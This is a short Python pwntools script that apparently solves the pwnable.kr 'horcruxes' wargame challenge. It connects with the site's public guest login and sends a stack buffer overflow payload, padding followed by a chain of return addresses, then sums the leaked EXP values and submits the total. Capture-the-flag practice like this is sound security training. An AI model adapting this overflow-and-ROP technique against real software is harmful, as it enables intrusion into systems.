from pwn import *





def main():
    #context.log_level = 'debug'
    ssh_con = ssh(host='pwnable.kr', user='horcruxes', password='guest', port=2222)
    p = ssh_con.remote('localhost', 9032)
    print(p.recvuntil(b'Select Menu:'))
    p.sendline(b'1')
    print(p.recvuntil(b"How many EXP did you earned? :"))
    payload = b"A"*120 
    payload += p32(0x804129d)
    payload += p32(0x80412cf)
    payload += p32(0x8041301)
    payload += p32(0x8041333)
    payload += p32(0x8041365)
    payload += p32(0x8041397)
    payload += p32(0x80413c9)
    payload += p32(0x0804150b)
    p.sendline(payload)
    res = p.recvuntil(b"Select Menu:")
    #print(res)
    
    sum = 0
    for item in res.split(b'\n'):
        if b'EXP' in item:
            print(item)
            sum += int(item.split(b'+')[1][:-1].decode())
            print(sum)

    #second try :)
    p.sendline(b'1')
    p.sendline(str(sum).encode())
    print(p.recvline())

    
    
if __name__ == "__main__":
    main()  